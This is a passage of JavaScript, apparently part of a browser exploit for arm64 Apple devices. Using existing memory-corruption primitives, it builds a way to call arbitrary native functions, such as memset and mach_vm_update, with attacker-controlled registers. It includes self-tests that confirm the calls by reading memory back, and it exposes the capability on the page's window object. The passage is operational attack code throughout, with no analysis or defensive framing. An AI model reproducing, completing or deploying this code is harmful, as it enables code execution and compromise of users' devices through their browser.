        if (!rp) return fail("plant", {
          u: hx(u), u00: hx(rd(env, u)), u08: hx(rd(env, u + 8n)),
          u10: hx(rd(env, u + 0x10n)), u20: hx(rd(env, u + 0x20n)),
          u28: hx(rd(env, u + 0x28n)), u30: hx(rd(env, u + 0x30n)),
          u38: hx(rd(env, u + 0x38n)), u70: hx(rd(env, u + 0x70n))
        });

        var xe = "";
        try { t.next(); } catch (e5) {
          xe = String(e5 && e5.message || e5).slice(0, 120);
        }

        var out = {
          ok: xe === "", xe: xe,
          target: { name: rt.name, slot: hx(rt.slotB), target: hx(rt.targetB),
                    qword: hx(calleeQ), gate: rt.gate },
          S: hx(env.S),
          layout: {
            h: hx(h), P: hx(P), B: hx(B), Q: hx(Q), X8: hx(X8), X9: hx(X9),
            CNT: hx(CNT), RBUF: hx(RBUF), SCRATCH: hx(SCR),
            P3: capture ? hx(P3) : null
          },
          regs: {
            x0: hx(x0), x1: hx(calleeQ), x1Controlled: false,
            x2: hx(x2), x3: hx(x3), x4: hx(x4), x5: hx(x5)
          },
          controlled: ["x0", "x2", "x3", "x4", "x5"],
          uncontrolled: {
            x1: "signed callee qword at dispatcher target (braaz x1)",
            x6: "inherited; not set by the chain",
            x7: "inherited; not set by the chain"
          }
        };
        if (capture) out.captured = hx(rd(env, P3 + 0x20n));
        if (opts.readback != null) out.readback = readBack(env, h, opts.readback);
        return out;
      } catch (e6) {
        return fail("throw", { m: String(e6 && e6.message || e6).slice(0, 120) });
      }
    }

    function readBytes(addr, len) {
      try {
        var env = envOf(win);
        if (env.e) return fail(env.e, env);
        var a = resolveValue(addr, 0n);
        if (a === null) return fail("addr");
        var rb = readBack(env, 0n, [{ addr: a, len: Number(len) }]);
        return rb && rb[0] ? rb[0] : fail("read");
      } catch (e) { return fail("throw"); }
    }

    function selfTest(opts) {
      opts = opts || {};
      var stage = opts.stage || "gates";
      try {
        var g = gates();
        if (!g.ok) return { ok: false, e: "gate", gates: g };
        if (stage === "gates") return g;
        if (stage === "memset") {
          var len = opts.len != null ? Number(opts.len) : 0x20;
          if (!(len >= 1 && len <= 0x400)) return { ok: false, e: "len" };
          var r = call("memset", { x0: "h+0x1c00", x2: len },
                       { readback: [{ addr: "h+0x1c00", len: len }] });
          if (!r || !r.ok) return { ok: false, e: "call", call: r };
          var fill = Number(BigInt(r.target.qword) & 0xffn);
          var want = "";
          for (var i = 0; i < len; i++) want += pad2(fill);
          var got = r.readback && r.readback[0] ? r.readback[0].hex : null;
          return {
            ok: got === want, stage: "memset", fillByte: fill,
            expectedHex: want, readback: r.readback, target: r.target,
            layout: r.layout, regs: r.regs, controlled: r.controlled,
            xe: r.xe
          };
        }
        if (stage === "mach") {
          var cap = opts.capture === true;
          var r2 = call("mach_vm_update",
                        { x0: 0n, x2: 0n, x3: "h+0x1b00",
                          x4: "h+0x1a00", x5: 0n },
                        { capture: cap,
                          readback: [{ addr: "h+0x1a00", len: 8 },
                                     { addr: "h+0x1b00", len: 8 }] });
          if (!r2 || !r2.ok) return { ok: false, e: "call", call: r2 };
          var cntHex = r2.readback && r2.readback[0] ? r2.readback[0].hex : null;
          var out = { ok: cntHex === "0000000000000000", stage: "mach",
                      capture: cap, readback: r2.readback, target: r2.target,
                      layout: r2.layout, regs: r2.regs,
                      controlled: r2.controlled, xe: r2.xe };
          if (cap) {
            out.captured = r2.captured;
            var cval = r2.captured == null ? null : BigInt(r2.captured);
            out.expected = "0x10000003";
            out.returnOk = cval !== null &&
                           (cval & 0xffffffffn) === 0x10000003n;
          }
          return out;
        }
        return { ok: false, e: "stage", stage: stage };
      } catch (e7) {
        return { ok: false, e: "throw", m: String(e7 && e7.message || e7).slice(0, 120) };
      }
    }

    function attach(sysObj) {
      if (!sysObj || (typeof sysObj !== "object" && typeof sysObj !== "function"))
        return false;
      try {
        sysObj.callX05 = fn;
        sysObj.x05 = fn;
        return true;
      } catch (e) { return false; }
    }

    function fn(target, args, opts) { return call(target, args, opts); }
    fn.VERSION = VERSION;
    fn.call = fn;
    fn.callX05 = fn;
    fn.gates = gates;
    fn.gate = gates;
    fn.selfTest = selfTest;
    fn.readBytes = readBytes;
    fn.attach = attach;
    fn.ADDR = ADDR;
    fn.LAYOUT = LAYOUT;
    fn.MASK = MASK;
    return fn;
  }

  function install(win) {
    var api = makeApi(win);
    if (win && typeof win === "object") {
      try {
        win.__ncX05 = api;
        api.attach(win.sys || win.NCSYS);
      } catch (e0) {}
    }
    return api;
  }

  return { VERSION: VERSION, MASK: MASK, ADDR: ADDR, LAYOUT: LAYOUT,
           makeApi: makeApi, install: install };
});
